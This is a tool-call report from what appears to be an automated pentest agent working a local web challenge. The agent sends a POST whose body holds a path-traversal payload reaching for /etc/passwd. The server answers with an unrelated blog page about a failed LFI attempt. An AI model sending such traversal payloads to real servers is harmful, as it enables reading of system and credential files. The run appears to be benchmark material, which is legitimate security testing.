# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: tool-call-94021be8204903c9c2f0f4ab
- **Identifier**: post_get_clean_body_payload

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form: {}
fuzztag: false
https: auto
max-body-size: 400
max-requests: 100
method: GET
packet: "POST /post.php?id=ScriptKiddie.php HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nContent-Type: application/x-www-form-urlencoded\r\nConnection: close\r\n\r\nid=../../../../etc/passwd"
query: {}
redirect-times: 3
runtime_id: 0c31c004-be0a-4261-ad9e-906a06fc081f
timeout: 15
variables: {}
``````````

## Execution Result Preview

``````````
RESULT:
{
  "artifact_error": null,
  "body_size": 7971,
  "duration_ms": 8,
  "filter_reason": "",
  "filtered": false,
  "keyword": "",
  "keyword_match_count": 0,
  "redirect_count": 0,
  "regexp": "",
  "regexp_match_count": 0,
  "regexp_valid": true,
  "request_built": true,
  "request_completed": true,
  "request_sent": true,
  "response_received": true,
  "status_code": 200,
  "transport_error": null
}

OBSERVATIONS:
[info] request: POST http://127.0.0.1:32987/post.php?id=ScriptKiddie.php
[info] request packet (163 bytes):
POST /post.php?id=ScriptKiddie.php HTTP/1.1
Host: 127.0.0.1:32987
Content-Type: application/x-www-form-urlencoded
Connection: close

id=../../../../etc/passwd
[info] response: HTTP/1.1 200 OK (body size: 7971)
[info] response packet (8189 bytes):
HTTP/1.1 200 OK
Date: Mon, 14 Dec 2026 11:12:25 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Connection: close
Content-Type: text/html; charset=UTF-8
Content-Length: 7971


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | How a Script Kiddie Tried to Hack the Unhackable</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navbar-expand-lg navbar-light bg-light">
    <div class="container">
        <!-- Navbar content split into two halves with flexbox -->
        <div class="d-flex justify-content-between w-100">
            <!-- Left side with "Encoder64 Blog" -->
            <a class="navbar-brand" href="/index.php">Encoder64 Blog</a>

            <!-- Right side with navigation links and toggler button -->
            <div>
                <button class="navbar-toggler" type="button" data-bs-toggle="collapse" data-bs-target="#navbarNavAltMarkup" aria-controls="navbarNavAltMarkup" aria-expanded="false" aria-label="Toggle navigation">
                    <span class="navbar-toggler-icon"></span>
                </button>
                <div class="collapse navbar-collapse justify-content-end" id="navbarNavAltMarkup">
                    <div class="navbar-nav">
                        <a class="nav-link active" aria-current="page" href="/index.php">Home</a>
                        <a class="nav-link" href="/about.php">About</a>
                        <a class="nav-link" href="/contact.php">Contact</a>
                    </div>
                </div>
            </div>
        </div>
    </div>
</nav>

    <!-- Header with Featured Post -->
    <header class="py-5 bg-light border-bottom mb-4">
        <div class="container">
            <div class="text-center my-5">
                <h1 class="fw-bolder">
                    How a Script Kiddie Tried to Hack the Unhackable                </h1>
                <p class="lead mb-3">
                    A humorous recount of a failed attempt to exploit my blog with a simple LFI vulnerability.                </p>
            </div>
            <div class="text-center mt-4">
                <a href="index.php" class="btn btn-primary btn-lg">Back to Home</a>
            </div>
        </div>
    </header>

    <!-- Main Content Section -->
    <div class="container">
        <div class="row">
            <!-- Blog Entries Column -->
            <div class="col-md-8">
                <div class="container mt-5">
    <img style="max-height: 600px;" src="static/images/script_kiddie.jpg"  class="img-fluid mb-4">
    <p>
        In the vast, echoing chambers of the internet, there lurks a variety of creatures. Today, let's talk about one of the lesser, yet noisily annoying entities: the script kiddie. Oh, and not just any kiddie—a wannabe cyberpunk who thought they could tango with Encoder64 using a textbook LFI trick. Cute, right?
    </p>
    <h2>The Myth, The Legend</h2>
    <p>
        As many of you know, my journey in the cyber realm is paved with the shattered dreams of those who dared to challenge my digital fortress. It's not just about the skills, but the sheer audacity to think outside the box—something our little intruder sorely lacks.
    </p>
    <h2>Script Kiddie's Folly</h2>
    <p>
        Let's set the scene: a quiet night, the hum of server fans filling the air, and then, a blip. A laughable attempt to exploit a well-documented LFI vulnerability. For those in the know, LFI lets you include files on a server through the web browser. It's like trying to sneak into a dragon's lair wearing a suit made of steaks. But alas, this dragon bites back.
    </p>
    <p>
        Our intrepid hacker, let's call them "PwnZilla123," decided it was their moment to shine by dropping a URL parameter straight out of a "Hacking 101" YouTube tutorial. Unfortunately for PwnZilla123, not only does my site run on a fortress of custom-coded security, it also snickers at such pedestrian moves.
    </p>
    <h2>Philosophy of a Hacker</h2>
    <p>
        While I craft digital shields and wield binary swords, I also preach and practice the ethical creed. My battlefield is strewn with the fallen scripts and broken codes of those who oppose the sanctity of the internet, yet I stand not as a destroyer, but as a protector.
    </p>
    <h2>Lessons Learned?</h2>
    <p>
        What can we learn from PwnZilla123's misadventure? First, if you aim at kings, you best not miss. Second, real hacking isn't something you can learn from an online crash course or get with a tool you downloaded from some shady corner of the internet.
    </p>
    <h2>Legacy and Future</h2>
    <p>
        As I continue my watch over our digital domains, let this be a lesson to all script kiddies: Encoder64 is watching, always watching. And to the rest of my fellow netizens, sleep soundly. For every PwnZilla123, there's an Encoder64, guarding the gates, one hack at a time.
    </p>
</div>            </div>

            <!-- Sidebar Widgets Column -->
            <div class="col-md-4">
    <!-- Search Widget -->
    <div class="card my-4">
        <h5 class="card-header">Search</h5>
        <div class="card-body">
            <div class="input-group">
                <input type="text" class="form-control" placeholder="Search for...">
                <span class="input-group-append">
                    <button class="btn btn-secondary" type="button">Go!</button>
                </span>
            </div>
        </div>
    </div>

    <!-- Categories Widget -->
    <div class="card my-4">
        <h5 class="card-header">Categories</h5>
        <div class="card-body">
            <div class="row">
                <div class="col-lg-6">
                    <ul class="list-unstyled mb-0">
                        <li><a href="#">Web Design</a></li>
                        <li><a href="#">HTML</a></li>
                        <li><a href="#">Freebies</a></li>
                    </ul>
                </div>
                <div class="col-lg-6">
                    <ul class="list-unstyled mb-0">
                        <li><a href="#">JavaScript</a></li>
                        <li><a href="#">CSS</a></li>
                        <li><a href="#">Tutorials</a></li>
                    </ul>
                </div>
            </div>
        </div>
    </div>

    <!-- Side Widget -->
    <div class="card my-4">
        <h5 class="card-header">Live Visitors</h5>
        <div class="card-body">
            <h6>Current Live Visitors: <span id="visitorCount">0</span></h6>
            <p>Top Countries:</p>
            <ul id="visitorCountries">
            </ul>
        </div>
    </div>
</div>

<script type="text/javascript">
    document.addEventListener('DOMContentLoaded', function() {
        const countries = ["Argentina", "Poland", "USA", "Canada", "Brazil", "India", "Germany", "France", "Australia", "Japan", "South Korea", "South Africa"];
        
        function updateVisitors() {
            const visitorCount = Math.floor(Math.random() * 500) + 100;
            document.getElementById('visitorCount').innerText = visitorCount;
            const selectedCountries = [];
            for (let i = 0; i < 3; i++) {
                const index = Math.floor(Math.random() * countries.length);
                if (!selectedCountries.includes(countries[index])) {
                    selectedCountries.push(countries[index]);
                }
            }
            const ul = document.getElementById('visitorCountries');
            ul.innerHTML = "";
            selectedCountries.forEach(country => {
                const li = document.createElement('li');
                li.innerText = country;
                ul.appendChild(li);
            });
        }
        updateVisitors();
        setInterval(updateVisitors, 5000);
    });
</script>        </div>
    </div>

    <!-- Bootstrap core JavaScript -->
    <script src="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/js/bootstrap.bundle.min.js"></script>

</body>
</html>


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261214-153931_pid578303/aispace/1513_session_20261214_0c31c/task_react-http12700132987youve_discovere-3MrzBHeO/tool_calls/45_do_http_request_post_get_clean_body_payload/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261214-153931_pid578303/aispace/1513_session_20261214_0c31c/task_react-http12700132987youve_discovere-3MrzBHeO/tool_calls/45_do_http_request_post_get_clean_body_payload/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261214-153931_pid578303/aispace/1513_session_20261214_0c31c/task_react-http12700132987youve_discovere-3MrzBHeO/tool_calls/45_do_http_request_post_get_clean_body_payload/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261214-153931_pid578303/aispace/1513_session_20261214_0c31c/task_react-http12700132987youve_discovere-3MrzBHeO/tool_calls/45_do_http_request_post_get_clean_body_payload/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261214-153931_pid578303/aispace/1513_session_20261214_0c31c/task_react-http12700132987youve_discovere-3MrzBHeO/tool_calls/45_do_http_request_post_get_clean_body_payload/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261214-153931_pid578303/aispace/1513_session_20261214_0c31c/task_react-http12700132987youve_discovere-3MrzBHeO/tool_calls/45_do_http_request_post_get_clean_body_payload/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261214-153931_pid578303/aispace/1513_session_20261214_0c31c/task_react-http12700132987youve_discovere-3MrzBHeO/tool_calls/45_do_http_request_post_get_clean_body_payload/manifest.json)
